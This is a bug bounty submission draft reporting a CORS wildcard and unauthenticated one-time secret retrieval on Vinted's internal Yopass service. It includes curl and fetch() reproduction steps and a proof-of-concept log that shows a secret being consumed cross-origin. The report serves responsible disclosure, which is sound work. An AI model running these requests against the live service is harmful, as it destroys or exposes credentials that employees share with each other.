# CORS-001 — Bugcrowd Submission Draft

**Program:** Vinted UAB (vinted-uab-mbb)  
**Target:** badger.it.vinted.com  
**Type:** CORS Misconfiguration / Sensitive Operation Without Authentication  
**Severity:** P3 (Medium)  
**Status:** CONFIRMED — Ready to submit  
**Prepared:** 2026-11-20

---

## Title

Yopass secret-sharing service (badger.it.vinted.com): CORS wildcard on unauthenticated secret endpoint allows cross-origin destruction and retrieval of one-time secrets

---

## Target

**Asset:** badger.it.vinted.com  
**Type:** Web Application / Internal Secret-Sharing Service  
**Program tier:** Secondary

---

## Summary

`badger.it.vinted.com` is Vinted's internal Yopass instance — a one-time secret sharing tool used by employees to securely exchange passwords, tokens, and sensitive credentials. The service is publicly reachable from the internet with no authentication required (`OIDC_ENABLED: false`, `REQUIRE_AUTH: false`).

**Two configuration weaknesses combine to create a P3 vulnerability:**

1. **CORS wildcard** (`Access-Control-Allow-Origin: *`) on the secret retrieval endpoint `GET /secret/{id}` — any JavaScript on any website can call this endpoint and receive the response.

2. **Unauthenticated one-time retrieval** — the `GET /secret/{id}` endpoint returns the encrypted secret blob AND marks it as consumed (one-time), all without any authentication or session. No token, cookie, or proof of identity is required.

**Result:** An attacker who learns the secret ID (which is in the URL path — sent to servers in HTTP requests, CDN logs, proxy logs, referrer headers, etc.) can:
1. Call `fetch("https://badger.it.vinted.com/secret/{id}", {headers: {Accept: "application/json"}})` from any website
2. Receive the encrypted blob in the response (CORS allows the read)
3. The secret is consumed — the legitimate recipient opens the URL and gets "Secret not found"

Additionally, `PREFETCH_SECRET: true` causes the client to fetch the secret immediately on page load, meaning even without active interception, the consumption is aggressive and hard to reverse.

---

## Steps to Reproduce

**Prerequisites:** None. No authentication, no VPN, no Vinted account required.

### Step 1 — Verify CORS wildcard and no-auth configuration

```bash
# Confirm CORS wildcard is active on the secret endpoint
curl -sI "https://badger.it.vinted.com/secret/FAKEUUID" \
  -H "Origin: https://evil.com" \
  -H "Accept: application/json"
```

**Response headers include:**
```
access-control-allow-origin: *
```

### Step 2 — Create a test one-time secret

```bash
# Create a test secret (PoC uses a disposable PGP-encrypted test value)
# The app encrypts the message in-browser, then POSTs to:
POST /create/secret
Content-Type: application/json

{"expiration": 3600, "message": "<PGP-encrypted-test-value>"}
```

**Response:**
```json
{"id": "<secret_id>"}
```

The shareable URL is `https://badger.it.vinted.com/#/s/{secret_id}/{decryption_key}` where:
- `{secret_id}` is in the URL path → sent to servers in HTTP requests
- `{decryption_key}` is in the URL fragment (#) → NOT sent to servers

### Step 3 — Cross-origin attacker consumes the secret

```bash
# Attacker knows the secret_id (leaked from logs, proxy, CDN, etc.)
# Attacker calls from their origin:
curl -s "https://badger.it.vinted.com/secret/{secret_id}" \
  -H "Accept: application/json" \
  -H "Origin: https://evil.com"
```

**Response: HTTP 200**
```json
{
  "expiration": 3600,
  "message": "-----BEGIN PGP MESSAGE-----\n...encrypted_blob...\n-----END PGP MESSAGE-----\n",
  "one_time": true
}
```

The encrypted blob is returned. The CORS wildcard allows cross-origin JavaScript to read this response. The secret is now consumed server-side.

### Step 4 — Legitimate recipient gets nothing

```bash
# Same request, one second later:
curl -s "https://badger.it.vinted.com/secret/{secret_id}" \
  -H "Accept: application/json"
```

**Response: HTTP 404**
```json
{"message": "Secret not found"}
```

---

## Proof of Concept

Verified on 2026-11-20 with a disposable test secret (test value "TEST-BB-HUNTER-CORS-PoC" encrypted with a randomly generated key):

```
# Step 1: Cross-origin fetch consumes the test secret
$ curl -s -H "Accept: application/json" \
       -H "Origin: https://evil.com" \
       "https://badger.it.vinted.com/secret/3BRPuSYpilbac2lLDmlNHh"

HTTP 200:
{"expiration":3600,"message":"-----BEGIN PGP MESSAGE-----\n\nw0wGGgkDCwMIyyHOFR/C4P7gK4uHQ...\n-----END PGP MESSAGE-----\n","one_time":true}

# Headers confirm CORS wildcard:
access-control-allow-origin: *

# Step 2: Second fetch by legitimate recipient
$ curl -s -H "Accept: application/json" \
       "https://badger.it.vinted.com/secret/3BRPuSYpilbac2lLDmlNHh"

HTTP 404:
{"message":"Secret not found"}
```

The test secret was destroyed. The legitimate recipient (who had the full URL with decryption key) would have received "Secret not found".

---

## Impact

**Primary impact — Denial of Service on secret delivery:**

Any attacker who learns a secret ID (leaked via proxy logs, CDN logs, referrer headers, Slack link previews, or any other HTTP logging) can destroy that one-time secret before the intended recipient reads it. For a service used to share passwords and tokens between Vinted employees, this means:
- Password resets shared via Yopass can be destroyed, locking out the recipient
- API tokens shared via Yopass can be destroyed without being read
- Any credential sharing workflow using this service is vulnerable to targeted disruption

**Secondary impact — Encrypted blob exposure:**

The attacker receives the PGP-encrypted blob. If the decryption key (URL fragment) is separately leaked via analytics, clipboard monitoring, or social engineering (the attacker sends the full URL to the victim asking them to verify it), the attacker can decrypt the content.

**Configuration amplifier — PREFETCH_SECRET:**

`PREFETCH_SECRET: true` causes the React app to fetch the secret immediately on page load. This means recipients cannot "read it slowly" — the fetch (and consumption) is automatic and instantaneous. There is no race window for the recipient to read it after the attacker's pre-emptive fetch.

---

## Suggested Remediation

1. **Remove CORS wildcard on `GET /secret/{id}`**: The secret retrieval endpoint should not set `Access-Control-Allow-Origin: *`. This endpoint performs a sensitive, destructive operation (consumes a one-time secret). CORS should be `null` or restricted to `https://badger.it.vinted.com`.
2. **Require authentication or a session token for retrieval**: Since Vinted uses OIDC/SSO for other internal tools, enabling `OIDC_ENABLED: true` would require employees to authenticate before accessing secrets.
3. **Consider IP allowlisting**: If the service is for internal use, restrict it to Vinted's corporate IP range.

---

## Notes

- **Target confirmed accessible from public internet**: `https://badger.it.vinted.com/` loads the Yopass interface with no VPN or auth required
- **Duplicate risk**: CrowdStream shows a P2 on "Encryption Service" submitted Oct 8. If that report covers this same host/vulnerability, this may be a duplicate. However, the specific CORS-wildcard + one-time-consumption combination was not documented in publicly visible CrowdStream context
- **EMS targets** (badger.it.vinted.com is `*.it.vinted.com` like ems.it.vinted.com) — both under Vinted secondary scope
- **Test secret** created with meaningless value and disposable key; expired within 1 hour

---

*Report prepared 2026-11-20 by researcher using Bugcrowd account cici@bugcrowdninja.com*
